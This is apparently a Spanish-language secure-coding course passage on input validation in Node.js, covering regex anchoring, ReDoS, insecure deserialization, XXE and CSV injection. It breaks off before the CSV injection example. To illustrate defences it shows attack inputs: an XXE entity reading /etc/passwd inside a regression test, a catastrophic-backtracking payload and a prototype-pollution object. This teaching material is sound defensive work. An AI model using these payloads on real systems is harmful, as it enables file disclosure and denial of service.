- Tutorial: [*Regular Expressions for Regular Folk*](https://refrf.shreyasminocha.me/), de Shreyas Minocha.
- Para probar patrones en vivo: [regex101.com](https://regex101.com) (elige el modo "ECMAScript/JavaScript").

## Usar expresiones regulares para validar

Muchos programas necesitan validar rápido el texto de fuentes no confiables, y las regex son una herramienta **especialmente útil** para eso:

| Ventaja | |
| --- | --- |
| **Rápidas de escribir** | Requieren muy poco tiempo de desarrollo |
| **Fáciles de usar y disponibles** | Están en casi todos los lenguajes |
| **Flexibles** | Sirven para muchas tareas de validación |
| **Compactas y rápidas de ejecutar** | |
| **Muy conocidas** | Mucha gente sabe leerlas |

Esto importa mucho: **si escribir la validación es demasiado difícil, a menudo no se hace**. Las regex no resuelven todos los problemas de validación, pero son tan útiles que **todo desarrollador debería saber usarlas**.

> 💡 Ojo: las regex se crearon para **buscar** patrones de texto, no para **validar** entradas contra un patrón. Son excelentes para validar, pero hay **algunas cosas que hay que saber** para usarlas bien con ese fin.

### Anclas: que coincida **toda** la entrada

El problema clave: por defecto, la mayoría de las implementaciones **buscan** el patrón **en cualquier parte** del texto. Para validar no queremos buscar: queremos saber si **toda la entrada coincide exactamente** con el patrón.

> La pregunta correcta es: **"¿Este texto coincide exactamente con este patrón?"**. Si no coincide, **se rechaza**. Y como en toda validación, el patrón debe ser **lo más restrictivo posible**.

La forma habitual de exigirlo es usar **anclas**:

| Ancla | Dónde va | Significado |
| --- | --- | --- |
| `^` (a veces `\A`) | Al **principio** del patrón | Coincide con el **inicio** |
| `$` (a veces `\z`) | Al **final** del patrón | Coincide con el **final** |

Con las dos anclas, **toda la entrada** debe cumplir el patrón.

| Patrón | Texto | Resultado | Por qué |
| --- | --- | --- | --- |
| `ca[brt]` | `abdicate` | ✅ coincide ❌ | Sin anclas: basta con que **contenga** "cat". **No sirve para validar** |
| `^ca[brt]$` | `abdicate` | ❌ no coincide ✅ | Toda la entrada debe ser exactamente `cab`, `car` o `cat` |
| `^ca[brt]$` | `cat` | ✅ coincide | |
| `^ca[brt]` | `catastrofe` | ✅ coincide ❌ | Falta el ancla final: solo exige que **empiece** así |
| `ca[brt]$` | `xxcat` | ✅ coincide ❌ | Falta el ancla inicial: solo exige que **termine** así |

#### Cuidado: las anclas cambian según la implementación y las opciones

En algunas implementaciones, según las opciones:

- `^` puede significar "inicio de **cualquier línea**" en vez de "inicio del texto".
- `$` puede significar "final de **cualquier línea**" en vez de "final del texto".

Como las notaciones varían, **hay que conocer tu sistema de regex concreto**. En JavaScript:

| Caso | Resultado | Lección |
| --- | --- | --- |
| `/^ca[brt]$/.test('<script>\ncat')` | `false` ✅ | Sin la bandera `m`, `^` y `$` son el inicio y el final **del texto** |
| `/^ca[brt]$/m.test('<script>\ncat')` | `true` ❌ | Con la bandera **`m`** (multilínea), `^` y `$` valen para **cada línea**: el `<script>` de la primera línea se cuela. **No uses `m` para validar** |
| `/\Acat\z/.test('cat')` | `false` ❌ | **JavaScript no tiene `\A` ni `\z`**: sin la bandera `u`, los toma como las letras "A" y "z". Usa `^` y `$` |

> En otros lenguajes es distinto: en **Ruby**, `^` y `$` son siempre de línea (hay que usar `\A` y `\z`), y en **Python** o **Perl**, `$` también acepta un salto de línea al final. Por eso la regla es: **conoce tu implementación**.

```js
// ✅ Patrón para validar en JavaScript: anclado, sin bandera m, lo más estrecho posible
const PLACA = /^[A-Z]{3}[0-9]{3}$/;

PLACA.test('ABC123');           // true
PLACA.test('xxABC123yy');       // false
PLACA.test('ABC123\n<script>'); // false
```

### Las regex no son iguales en todos los lenguajes

Casi todos los lenguajes tienen al menos una buena implementación de regex, y comparten muchas funciones, pero **suelen tener pequeñas diferencias**. Con una implementación nueva para ti, **revisa siempre la documentación**, sobre todo en operaciones que no hayas usado. Y ten cuidado al **reutilizar un patrón en otro entorno**.

#### Tipos principales

| Tipo | Dónde se usa | Características |
| --- | --- | --- |
| **BRE** (*Basic Regular Expression*) | Por defecto en `grep` y `sed`. Estándar POSIX | Sintaxis algo incómoda: para validar suele ser mejor ERE |
| **ERE** (*Extended Regular Expression*) | Estándar POSIX; habitual en programas en C | Añade paréntesis para agrupar y `+` ("uno o más"). Ejemplo: `[B-D]+` es "una o más letras B, C o D" |
| **PCRE** (*Perl Compatible Regular Expressions*) | Familia usada por muchos lenguajes | Extensión de ERE: añade cosas como `\d` para dígitos |

#### En qué se diferencian

| Diferencia | Qué puede variar | En JavaScript (probado) |
| --- | --- | --- |
| **Coincidir con toda la entrada** | Algunas tienen una opción o un método propio en vez de las anclas. Asegúrate de que compare **todo**: algunos métodos solo comprueban el principio | No hay método de "coincidencia completa": usa `^` y `$` |
| **`^`** | Inicio de todo el texto, o inicio de **cualquier línea** (suele controlarlo una opción multilínea) | Inicio del texto; de cada línea con la bandera `m` |
| **`$`** | Final del texto, o final de **cualquier línea**; en algunos sistemas acepta además un salto de línea final. Algunos exigen `\z`, y **Python exige `\Z`** | Final del texto; de cada línea con `m` |
| **`.`** | No siempre coincide con el salto de línea `\n`; suele haber una opción | No coincide con `\n`, salvo con la bandera `s` |
| **Unicode** | Algunas lo soportan bien; otras no | Con la bandera `u`, `.` coincide con un emoji completo; sin `u`, no |
| **Carácter NUL** (byte 0) | Algunas lo manejan; otras no. Si no, **comprueba que no haya NUL antes** de pasar el texto a la regex | Lo maneja: `/^[a-z]+$/` rechaza `"abc\0def"` |
| **Mayúsculas** | Casi siempre distinguen por defecto, con una opción fácil para no hacerlo. Y qué caracteres coinciden **depende del locale** | Distingue por defecto; `i` para no distinguir |

> Ejemplo de locale: en inglés (`en`) y en el locale `C`, `I` coincide con `i`, pero **en turco no**. Ahí `I` coincide con `ı` (i sin punto).

> 💡 Hasta pequeñas diferencias de sintaxis (anclas, saltos de línea, mayúsculas) pueden causar **errores sutiles de validación o problemas de seguridad**. Revisa siempre la documentación.

#### Cómo anclar toda la entrada en cada plataforma

Según [*Correctly Using Regular Expressions for Secure Input Validation*](https://best.openssf.org/Correctly-Using-Regular-Expressions). **No hace falta memorizarla**: lo importante es usar los símbolos correctos **para tu plataforma**.

| Plataforma | Al principio | Al final |
| --- | --- | --- |
| **POSIX BRE, POSIX ERE y ECMAScript (JavaScript)** | `^` (no `\A`) | `$` (ni `\z` ni `\Z`) |
| Perl, .NET/C# | `^` o `\A` | `\z` (no `$`) |
| Java | `^` o `\A` | `\z`; `$` funciona, pero hay documentos que se contradicen |
| PHP | `^` o `\A` | `\z`; o `$` con el modificador `D` |
| PCRE | `^` o `\A` | `\z`; o `$` con `PCRE2_DOLLAR_ENDONLY` |
| Go, crate `regex` de Rust y RE2 | `^` o `\A` | `\z` o `$` |
| **Python** | `^` o `\A` | `\Z` (ni `$` ni `\z`) |
| **Ruby** | `\A` (no `^`) | `\z` (no `$`) |

> Estas diferencias parecen sutiles, pero pueden **cambiar por completo** cómo funciona tu validación. Comprueba cómo interpreta tu motor las anclas, los finales de línea y las reglas de caracteres **antes de confiar en él en producción**.

### Alternativas (`|`): agrúpalas siempre entre paréntesis

Casi todas las implementaciones admiten **alternativas** (*branches*): `aa|bb|cc` coincide con `aa`, `bb` o `cc`. Todas las ERE y PCRE las soportan, e incluso algunas BRE si se escriben `\|` en lugar de `|`.

La **prioridad** del `|` es la estándar, pero **no es la que mucha gente espera**: el `|` tiene **menos prioridad** que las anclas, así que divide **todo** el patrón en dos mitades.

| Patrón | Qué significa en realidad |
| --- | --- |
| `^aa\|bb$` | "**empieza** por `aa`" **O** "**termina** en `bb`" |
| `^(aa\|bb)$` | "es **exactamente** `aa` o `bb`" ✅ |

| Texto | `/^aa\|bb$/` | `/^(aa\|bb)$/` |
| --- | --- | --- |
| `aa` | ✅ | ✅ |
| `bb` | ✅ | ✅ |
| `aa<script>` | ✅ **se cuela** | ❌ rechazado |
| `<script>bb` | ✅ **se cuela** | ❌ rechazado |

> 💡 Al validar, una secuencia de alternativas **sin paréntesis** es prácticamente **siempre un error**. Cada vez que uses `|`, **agrupa toda la expresión con alternativas entre paréntesis**.

```js
// ❌ Acepta "DROP TABLE; publico" porque basta con que termine en "publico"
/^particular|publico$/

// ✅ Solo "particular" o "publico", exactamente
/^(particular|publico)$/

// ✅ Igual, con grupo "no capturante" (?:...) si no necesitas el valor capturado
/^(?:particular|publico)$/
```

### Pruebas negativas

Siempre debes saber **qué no debe aceptar** tu software, y usar algunos de esos ejemplos como **tests automáticos** para confirmar que la validación funciona.

Esto es **especialmente importante con regex**: es fácil escribir una que **parece correcta** pero acepta sin querer entradas que no debería.

> 💡 Incluye **casos de prueba negativos** (entradas que el sistema debe **rechazar**) en tus tests automáticos. Probar con entradas válidas e inválidas detecta errores sutiles, como **anclas o paréntesis que faltan**, antes de que lleguen a producción.

```js
// validaciones.test.js — Jest (casos probados)
const USO   = /^(particular|publico)$/;
const PLACA = /^[A-Z]{3}[0-9]{3}$/;

describe('USO', () => {
  test.each(['particular', 'publico'])('acepta %p', (v) => expect(USO.test(v)).toBe(true));

  test.each([
    '',                       // vacío
    'particularX',            // detecta un ancla final que falte
    'Xpublico',               // detecta un ancla inicial que falte
    'DROP TABLE; publico',    // detecta el error de prioridad del "|"
    'particular\npublico',    // detecta el uso de la bandera m
    'PARTICULAR',             // mayúsculas no permitidas
    'particular ',            // espacio al final
  ])('rechaza %p', (v) => expect(USO.test(v)).toBe(false));
});

describe('PLACA', () => {
  test.each(['ABC123', 'XYZ999'])('acepta %p', (v) => expect(PLACA.test(v)).toBe(true));

  test.each([
    'abc123', 'ABC12', 'ABC1234', 'xABC123', 'ABC123\n', 'ABC-123',
    'ＡBC123',                 // "A" de ancho completo (Unicode)
  ])('rechaza %p', (v) => expect(PLACA.test(v)).toBe(false));
});
```

> Si alguien cambia `USO` por el patrón con el error, `/^particular|publico$/`, el test `rechaza "DROP TABLE; publico"` **falla** y lo detecta antes del despliegue. Para eso sirven las pruebas negativas.

## ReDoS: denegación de servicio por expresiones regulares

Todo código nuevo puede introducir una vulnerabilidad, **sobre todo el que busca mejorar la seguridad**, porque un fallo ahí afecta justo a la seguridad.

Al añadir validaciones con regex puedes introducir sin querer un **ReDoS** (*Regular Expression Denial of Service*): el atacante fuerza casos en los que la regex tarda **muchísimo** en ejecutarse (incluso **días o años**). Resultado: una **denegación de servicio**, en la que **unos pocos datos** bastan para dejar el servicio **no disponible**.

> No es teórico: en **2020** se encontró en el paquete de npm **`websocket-extensions`** y en su versión de Ruby: [CVE-2020-7662](https://www.cve.org/CVERecord?id=CVE-2020-7662) y [CVE-2020-7663](https://www.cve.org/CVERecord?id=CVE-2020-7663).

⚠️ La mayoría de las implementaciones tienen un **peor caso de tiempo exponencial** respecto al tamaño de la entrada: incluso entradas pequeñas pueden provocar ralentizaciones enormes.

### Cómo funcionan los motores de regex

| | **DFA** (autómata finito determinista) | **NFA** (autómata finito no determinista) |
| --- | --- | --- |
| **Velocidad** | Rápido y eficiente | Depende del patrón |
| **Retroceso** (*backtracking*) | **Nunca** retrocede | Puede retroceder **una y otra vez**, probando muchas combinaciones |
| **ReDoS** | ✅ **Inmune** | ⚠️ **Potencialmente vulnerable** |
| **Funcionalidad** | Limitada | Más flexible y expresivo |
| **Uso** | RE2, Go, Rust `regex` | **La mayoría de los motores modernos**, incluido el de **JavaScript (V8)** |

Los motores NFA son los **más comunes** y los **más expuestos**: con ciertos patrones caen en un peor caso donde **exploran todos los caminos posibles**. Para muchos patrones no es un problema, pero algunos hacen ese peor caso **terrible**.

### Medido en Node.js

El patrón clásico vulnerable es `^(a+)+$`: un cuantificador **dentro de otro**. Ante un texto que casi coincide (muchas `a` y un `!` al final), el motor prueba **todas** las formas de repartir las `a` entre los dos `+` antes de rendirse:

| Entrada (`'a'` × n + `'!'`) | Tiempo con `/^(a+)+$/` |
| --- | --- |
| n = 22 | 25 ms |
| n = 24 | 111 ms |
| n = 26 | 402 ms |
| n = 36 | ~7 minutos (extrapolado: el tiempo se **duplica** con cada carácter) |
| n = 46 | ~días |

En cambio, el patrón equivalente **sin anidar**, `/^a+$/`, procesa **100 000** caracteres en **0,6 ms**.

> **En Node.js es todavía más grave**: Node es **monohilo**. Mientras la regex trabaja, el **event loop queda bloqueado** y el servidor no atiende **ninguna** otra petición. Una sola petición maliciosa tumba la API para todos.

```js
// ❌ Cuantificadores anidados: vulnerable a ReDoS
app.get('/buscar', (req, res) => {
  if (/^(a+)+$/.test(req.query.q)) { /* ... */ }   // ?q=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa! bloquea el servidor
});

// ✅ Limita la longitud ANTES de aplicar la regex, y usa patrones sin anidar
app.get('/buscar', query('q').isLength({ max: 80 }).matches(/^a+$/), handler);
```

### Retroceso catastrófico

El peor caso aparece cuando un patrón cumple dos condiciones (según OWASP):

1. Usa **repetición** (`+` o `*`) sobre **subexpresiones complejas**, y
2. Dentro de esas subexpresiones repetidas hay **más repeticiones** o expresiones que coinciden con un **sufijo** de otra coincidencia.

**Ejemplo:** `^(a+)+$` con la entrada `aaaaX`. El motor NFA empareja la primera `a`, pero con la siguiente tiene dos opciones: ¿aplica el `+` **interior** o el **exterior**? La mayoría prueba primero el interior y retrocede cuando falla. En el peor caso **prueba todas las combinaciones**:

| Entrada | Caminos que prueba (todos fallan por la `X`) |
| --- | --- |
| `aaaaX` (4 `a`) | 16 |
| 16 `a` + `X` | 65 536 |
| 80 `a` + `X` | Tantos que provoca una **denegación de servicio** |

Cada `a` adicional **duplica** los caminos. A estos patrones se les llama **regex vulnerables** o, en la industria, ***evil regexes*** (no porque las escriba un atacante, sino porque su peor caso es "malvado"). El fenómeno se llama **retroceso catastrófico** (*catastrophic backtracking*).

### Cómo evitar el ReDoS

| Solución | Detalle | En Node.js |
| --- | --- | --- |
| **Usar un motor DFA** | No es vulnerable. Pero suele ser menos capaz y más difícil de instalar, así que **se usa poco** | El paquete **`re2`** de npm; o el motor lineal experimental de V8 (`--enable-experimental-regexp-engine` y la bandera `l`) |
| **Modificar la regex** (lo habitual) | Desconfía de cualquier grupo `(...)` que tenga alternativas o termine en repetición **y además se repita**. Reescríbelo para que el siguiente carácter decida sin ambigüedad si la repetición continúa: `^(a+)+$` → `^a+$`. Usa **cuantificadores posesivos** o **grupos atómicos** si tu motor los tiene. Evita la repetición **ilimitada** (`{0,5}` en vez de `*`) | JavaScript no tiene cuantificadores posesivos ni grupos atómicos: reescribe el patrón. Herramientas como `eslint-plugin-regexp` o `safe-regex` detectan patrones peligrosos |
| **Limitar la longitud** | **Comprueba la longitud primero.** Si la entrada es corta, el crecimiento exponencial termina siendo un tiempo total pequeño | `isLength({ max: 80 })` **antes** de `.matches(...)` |
| **Poner un timeout** | A la regex (si se puede) o a toda la aplicación. Ruby 3.2 tiene `Regexp.timeout`; .NET, `MatchTimeout` | `RegExp` **no tiene timeout**; se puede envolver con `vm` (ver abajo) |
| **No ejecutar regex de atacantes** | Una regex es, en general, **un programa**. Que el atacante ejecute su propia regex en su máquina no importa, pero **no ejecutes en tu sistema regex que te mande él** | Nunca hagas `new RegExp(req.query.patron)` |

#### Timeout para regex en Node.js (probado)

```js
const vm = require('node:vm');

// Ejecuta re.test(texto) con un límite de tiempo; si se pasa, lo corta
function testConTimeout(patron, texto, ms = 50) {
  try {
    return vm.runInNewContext('re.test(texto)', { re: patron, texto }, { timeout: ms });
  } catch (e) {
    if (e.code === 'ERR_SCRIPT_EXECUTION_TIMEOUT') return false;   // se trata como entrada inválida
    throw e;
  }
}

testConTimeout(/^(a+)+$/, 'a'.repeat(40) + '!');           // false, cortado a los ~50 ms (sin timeout: horas)
testConTimeout(/^[A-Z]{2}-[0-9]+-[0-9]+$/, 'AX-794-7');    // true, ~1 ms
```

> `vm` se usa aquí **solo para el timeout**, con un patrón escrito por ti. **No es un sandbox de seguridad**: no sirve para ejecutar código de terceros.

#### Con express-validator

express-validator **no tiene timeout**: `.matches()` usa el `RegExp` normal. Además, los validadores de una cadena **se ejecutan todos aunque falle uno anterior**, salvo que uses `.bail()`. Para tener timeout, usa un validador personalizado con `.custom()`: [`ejemplos/regexConTimeout.js`](ejemplos/regexConTimeout.js).

```js
const { query } = require('express-validator');
const { regexConTimeout } = require('./ejemplos/regexConTimeout');

app.get('/parts',
  query('id').custom(regexConTimeout(/^[A-Z]{2}-[0-9]+-[0-9]+$/, {
    timeoutMs: 50,
    maxLength: 80,
    onTimeout: (evento) => logger.warn({ ...evento, tipo: 'posible_redos' }, 'Validación cortada por timeout'),
  })),
  handler);
```

| Entrada | Resultado (probado) |
| --- | --- |
| `AX-794-7` | ✅ válido (~2 ms) |
| `ax-794-7` | ❌ `Formato inválido` |
| 81 caracteres | ❌ `Máximo 80 caracteres` (no llega a ejecutar la regex) |
| `123` (no es texto) | ❌ `Debe ser texto` |
| `/^(a+)+$/` con 40 `a` + `!` | ❌ `La validación tardó demasiado`, cortado a los ~51 ms, y se **registra el evento** |

#### Versión más robusta: la regex en un *worker thread*

`vm` corta la regex, pero **mientras corre** (hasta `timeoutMs`) **sigue bloqueando el hilo principal**. Con muchas peticiones maliciosas seguidas, cada una congela el servidor ese tiempo. Con un **worker thread**, la regex corre **en otro hilo**: el event loop principal sigue libre y, si se pasa del tiempo, **se termina el worker** y se crea uno nuevo.

Archivos: [`ejemplos/regexEnWorker.js`](ejemplos/regexEnWorker.js) (el validador para `.custom()`, ahora **asíncrono**) y [`ejemplos/regexWorker.js`](ejemplos/regexWorker.js) (el código que corre en el worker).

```js
const { regexConTimeoutWorker } = require('./ejemplos/regexEnWorker');

app.get('/parts',
  query('id').custom(regexConTimeoutWorker(/^[A-Z]{2}-[0-9]+-[0-9]+$/, { timeoutMs: 50, maxLength: 80 })),
  handler);
```

**Medido con 10 ataques `/^(a+)+$/` seguidos** (timeout de 50 ms), contando cuántas veces pudo ejecutarse un `setInterval` de 5 ms mientras tanto:

| Versión | Duración | Ticks del event loop | Interpretación |
| --- | --- | --- | --- |
| `vm` | ~505 ms | **0** de ~101 | El servidor quedó **congelado** medio segundo |
| *worker thread* | ~526 ms | **101** de ~105 | El servidor siguió **respondiendo con normalidad** |

Costo en el caso normal: **100 validaciones válidas en ~31 ms** (unos 0,3 ms cada una, por el envío de mensajes entre hilos).

> Detalle encontrado al probarlo: `worker.unref()` hay que llamarlo **después** de registrar los listeners de `message`; si no, el puerto queda referenciado y el proceso nunca termina (problema en tests de Jest).

> En producción, en vez de un solo worker, conviene un **pool** de workers, por ejemplo con **Piscina**, que admite cancelar tareas con `AbortSignal`.

### Contexto: no todo reporte de ReDoS es una vulnerabilidad real

- ReDoS **solo** es una vulnerabilidad real cuando la regex corre en un **sistema de confianza** y procesa **entrada no confiable**.
- Muchas herramientas detectan regex vulnerables pero **no comprueban si la entrada es no confiable**, así que pueden **inundar** a los desarrolladores con supuestas "vulnerabilidades" que no lo son.
- Medidas como el **tamaño máximo** y los **timeouts** pueden eliminar el impacto en la práctica.
- Incluso cuando es real, ReDoS suele causar **solo denegación de servicio**, no pérdida de **confidencialidad** ni de **integridad**: a menudo es **menos grave** o no es realmente explotable.

> 💡 Si te llegan muchos reportes de ReDoS, **comprueba que la regex procese entrada no confiable** antes de tratarlos como críticos (ver *"ReDoS 'vulnerabilities' and misaligned incentives"*, de Enosuchblog).

## Deserialización insegura

No aceptes a ciegas formatos de datos complejos: asegúrate de que aceptar entrada de una fuente no confiable **no cause un problema de seguridad**.

**Deserializar** es convertir una secuencia (de bytes o caracteres) en un **formato interno**, lo que puede crear varios objetos. Pasa sobre todo al **leer datos de la red o del almacenamiento**. Si la fuente no es confiable, el atacante puede enviar una secuencia manipulada:

| Problema | Ejemplo |
| --- | --- |
| **Valores inesperados** | Una cookie estructurada dice `admin=n`; el atacante la cambia a `admin=y`. Si el programa la acepta a ciegas, **el atacante pasa a ser administrador** |
| **Ejecución de código** | Deserializar puede **crear clases o instancias**, o **llamar a métodos elegidos por el atacante** con sus argumentos. Es especialmente peligroso en formatos pensados para guardar objetos arbitrarios, como **`pickle` de Python**, que ejecuta código automáticamente en ciertos casos al deserializar |

> 💡 **La solución más segura es no aceptar objetos serializados de fuentes no confiables.**

### En Node.js

| Caso | Riesgo |
| --- | --- |
| `JSON.parse` | **No ejecuta código** (es un formato de datos primitivos), pero **sí acepta valores inesperados**: `{"admin": true}` |
| *Prototype pollution* | `JSON.parse('{"__proto__": {...}}')` crea una clave `__proto__`. Si después haces un **merge recursivo ingenuo** con ese objeto, contaminas `Object.prototype` y **todos los objetos** heredan la propiedad (comprobado: `({}).esAdmin` pasa a ser `true`) |
| Paquetes como `node-serialize` | Permitían **ejecutar código** al deserializar (CVE-2017-5941). **No los uses con datos no confiables** |

### Cómo defenderse

#### 1. Usa formatos de serialización seguros

Si tienes que aceptar objetos serializados de fuentes no confiables, usa formatos que **no permitan ejecutar código**, por ejemplo los que solo admiten **tipos primitivos** (como JSON).

- Esto evita el problema de la **ejecución de código**, pero **no** el de los **valores inesperados**.
- Por eso, después hay que **validar** la entrada con las técnicas de esta nota (por ejemplo, JSON Schema con `additionalProperties: false`, que además bloquea `__proto__`).

#### 2. Autentica antes de deserializar

A veces se puede evitar el ataque con una **comprobación de autenticidad**: en el fondo, **convertir datos no confiables en confiables**. Antes de deserializar, verifica que los datos vienen de una fuente de confianza con:

- Una **firma digital**
- Un **código de autenticación de mensajes** (**MAC**, como HMAC)
- **Cifrado autenticado** o una medida similar

Es muy común en aplicaciones web: el servidor manda datos al cliente (por ejemplo, en una **cookie**) y luego los recibe de vuelta. Es seguro **siempre que el servidor verifique la integridad antes de deserializar**, para que el atacante no pueda crearlos ni alterarlos.

```js
// Cookie firmada con HMAC: se verifica ANTES de hacer JSON.parse (probado)
const crypto = require('node:crypto');
const SECRETO = process.env.COOKIE_SECRET;

function firmar(obj) {
  const datos = Buffer.from(JSON.stringify(obj)).toString('base64url');
  const mac = crypto.createHmac('sha256', SECRETO).update(datos).digest('base64url');
  return `${datos}.${mac}`;
}

function verificar(token) {
  const [datos, mac] = String(token).split('.');
  if (!datos || !mac) return null;
  const esperado = crypto.createHmac('sha256', SECRETO).update(datos).digest();
  const recibido = Buffer.from(mac, 'base64url');
  if (recibido.length !== esperado.length || !crypto.timingSafeEqual(recibido, esperado)) return null;
  return JSON.parse(Buffer.from(datos, 'base64url').toString('utf8'));   // solo si la firma es válida
}

// Si el atacante cambia {"admin": false} por {"admin": true}, la firma deja de coincidir → null
```

> En la práctica, para esto se usan soluciones probadas: las **cookies firmadas** de `cookie-parser` o `express-session`, o **JWT** verificados con `jwt.verify()`. Es justo lo que **le faltaba al lab SecureBank**: la cookie `uid` no estaba firmada.

#### 3. Restringir los tipos (con precaución)

Algunos recomiendan permitir deserializar **solo ciertas clases**. Pero con los años se han encontrado **muchas formas de saltarse** esta técnica. Sirve como **hardening** o para detectar errores pronto, pero **no debe ser la única defensa**.

> ⚙️ **Defensa en profundidad:** combina formatos seguros, autenticación y validación. Cada una cubre una debilidad distinta; juntas, si una falla, otra impide que el atacante convierta datos no confiables en un riesgo.

> 🗒️ **Nota del curso:** la deserialización insegura fue el **n.º 8 del OWASP Top 10 de 2017** y está en el CWE Top 25 (n.º 13 en 2021 y n.º 23 en 2019): [**CWE-502**](https://cwe.mitre.org/data/definitions/502.html) (*Deserialization of Untrusted Data*). También forma parte de **A08:2021** (*Software and Data Integrity Failures*), que sigue como **A08:2025**. Puede ser más difícil de encontrar, pero una vez encontrada puede dar **control total del sistema** al atacante.

## Validar formatos de datos complejos

A veces un programa debe aceptar **estructuras de datos complejas** como **XML, HTML, JSON o CSV**. Técnicamente son cadenas de texto, pero tienen su propia **estructura interna**, más compleja.

1. **Usa librerías diseñadas para cada formato**, siempre que estén pensadas para manejar **entrada potencialmente maliciosa** de forma segura.
2. **Rechaza las estructuras que no sean sintácticamente válidas.**
3. Cuando corresponda, **comprueba que cumplan el esquema** que deben seguir. Lo ideal es que la librería te deje especificar **exactamente qué aceptar** y rechace todo lo demás.
4. Si esos mecanismos no validan del todo, **complétalos con validación adicional**.

| Formato | Librería habitual en Node | Validación del esquema |
| --- | --- | --- |
| JSON | `JSON.parse` / `express.json()` | JSON Schema con **Ajv** (ver abajo) |
| HTML | `sanitize-html` | Allowlist de etiquetas y atributos (ver "Usar librerías de validación") |
| CSV | `csv-parse` | Validar cada columna de cada fila (tipos, rangos, longitudes) |
| XML | `fast-xml-parser` | Validar los campos extraídos; ojo con las **entidades externas** |

> 💡 Aunque uses librerías de confianza, **la validación sigue siendo responsabilidad tuya**. Supón siempre que los datos externos pueden estar **mal formados o ser maliciosos**, por común que sea el formato.

## Validar XML

Muchos datos y mensajes se codifican en **XML** (*Extensible Markup Language*), que además es la base de otros formatos como **SOAP** (*Simple Object Access Protocol*).

### Bien formado vs válido

Son dos términos que se confunden a menudo:

| | **Bien formado** (*well-formed*) | **Válido** (*valid*) |
| --- | --- | --- |
| **Qué significa** | Cumple las **reglas de sintaxis**: toda etiqueta abierta se cierra, los elementos están bien anidados… | Cumple un **esquema** concreto, que define qué etiquetas se permiten, cómo se anidan y qué elementos son obligatorios |
| **¿Obligatorio?** | **Como mínimo**, verifica que el XML esté bien formado. Hay librerías para eso, y las aplicaciones solo deberían aceptar XML bien formado | Un esquema riguroso funciona como **allowlist**: validarlo antes de aceptar el XML ayuda a contrarrestar ataques |

- **Nunca dejes que el atacante elija el esquema**: decide tú qué esquemas son aceptables y usa esos.
- Si no hay esquema y solo necesitas extraer una **pequeña parte** del XML, puede que no valga la pena crear uno (pero valida lo que extraes).

### XXE: entidades externas de XML

Si usas XML, hay una vulnerabilidad común que **tienes** que contrarrestar: **XXE** (*XML External Entities*).

XML admite **referencias externas** que se cargan **automáticamente** al cargar el documento original. Pueden apuntar a **cualquier archivo o URL**, así que un atacante puede enviar un XML que haga que tu servidor **cargue otros archivos o URLs** y los coloque dentro del documento.

Esta función existe por una razón, y algunos sistemas dependen de ella legítimamente. Pero **muchos desarrolladores no saben que existe**, y eso ha causado muchas vulnerabilidades.

```xml
<!DOCTYPE letter [
  <!ENTITY part1 SYSTEM "http://www.example.com/part1.xml">     <!-- carga una URL: posible SSRF -->
  <!ENTITY part2 SYSTEM "../../../secrets/part2.xml">           <!-- lee un archivo del servidor -->
]>
<building>
  &part1; &part2;    <!-- aquí se inserta el contenido de esas referencias -->
</building>
```

| Lo que puede lograr el atacante | Cómo |
| --- | --- |
| **Leer archivos del servidor** | Con una entidad que apunte a una ruta local (`../../../secrets/...`, `/etc/passwd`) |
| **SSRF** | Con una entidad que apunte a una URL interna (lo mismo que viste en el lab SecureBank) |
| **Denegación de servicio** | Con entidades que se expanden unas a otras de forma exponencial (el ataque conocido como *billion laughs*) |

### Cómo prevenirlo

Regla general: **no aceptes referencias externas sin comprobar** de fuentes no confiables. Opciones:

| Solución | Detalle |
| --- | --- |
| **Configurar el lector de XML para ignorar o rechazar las referencias externas** | Como la mayoría de las aplicaciones no usan entidades externas, suele ser **lo más fácil**. **Comprueba en tus tests automáticos que siguen ignorándose** (una actualización de la librería podría cambiarlo) |
| **Prohibir o comprobar con allowlist** cada referencia externa antes de usarla | Para los casos que sí las necesitan |
| **No usar XML** (ni formatos basados en XML, como SOAP) | Formatos como **JSON** no tienen este mecanismo, así que **no pueden tener este problema** |

En Node.js, según la documentación de cada librería (no lo he ejecutado aquí):

| Librería | Comportamiento |
| --- | --- |
| `fast-xml-parser` | No resuelve entidades externas: el riesgo principal es aceptar XML que no validas después |
| `libxmljs2` | La opción **`noent: true`** activa la sustitución de entidades: **no la actives** con XML no confiable. Añade también `nonet: true` para impedir accesos a la red |

```js
// Test de regresión: el parser debe seguir ignorando las entidades externas
test('no resuelve entidades externas (XXE)', () => {
  const xml = `<?xml version="1.0"?>
    <!DOCTYPE x [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
    <x>&xxe;</x>`;
  const resultado = JSON.stringify(parsearXml(xml));   // tu función que envuelve al parser
  expect(resultado).not.toContain('root:');            // si apareciera, estaría leyendo el archivo
});
```

Más información: [OWASP — XML External Entities (XXE)](https://owasp.org/www-project-top-ten/2017/A4_2017-XML_External_Entities_(XXE).html).

> 🗒️ **Nota del curso:** XXE fue el **n.º 4 del OWASP Top 10 de 2017** y está en el CWE Top 25 (n.º 17 en 2019 y n.º 23 en 2021): [**CWE-611**](https://cwe.mitre.org/data/definitions/611.html) (*Improper Restriction of XML External Entity Reference*). En el OWASP Top 10 de 2021 se integró en *Security Misconfiguration*, que en 2025 es **A02**.

## Validar HTML

Para aceptar HTML, normalmente puedes **apoyarte en una librería**:

1. Dale una **lista de etiquetas permitidas** (por ejemplo, `<p>`) y de **atributos permitidos** (por ejemplo, `href`).
2. Todo lo que **no** esté permitido se **elimina o se rechaza**.

Así desaparecen las etiquetas peligrosas como `<script>` que vengan de fuera (siempre que **no incluyas** etiquetas peligrosas en tu lista).

> La clave en la práctica: usa una librería con **valores por defecto seguros**. Si solo permites `<p>`, `<i>` y `<b>`, y atributos seguros como `id`, **el daño posible queda muy limitado**.

Ejemplo con `sanitize-html` en la sección [Usar librerías de validación](#usar-librerías-de-validación).

## Validar CSV

En teoría, el formato **CSV** (*comma separated values*) es simple: cada línea es un registro y los campos van separados por comas. La primera línea suele ser la **cabecera** con los nombres de los campos. **Inclúyela siempre**: hace el CSV más extensible y mucho más fácil de manejar con otras herramientas.

En la práctica hay **mucha variación** entre formatos CSV. Pero para la seguridad el problema mayor es otro.

### Inyección de CSV (fórmulas)

Algunas herramientas, como **Microsoft Excel** y **LibreOffice**, **ejecutan** ciertas construcciones al leer un CSV, aunque parezca un formato solo de datos.

- Un campo que empieza por **`=`** se interpreta como "ejecuta estas funciones", y esas funciones **pueden acceder a datos externos**.
- En algunas hojas de cálculo, un campo como este **envía datos de la hoja a un sitio externo**:

```
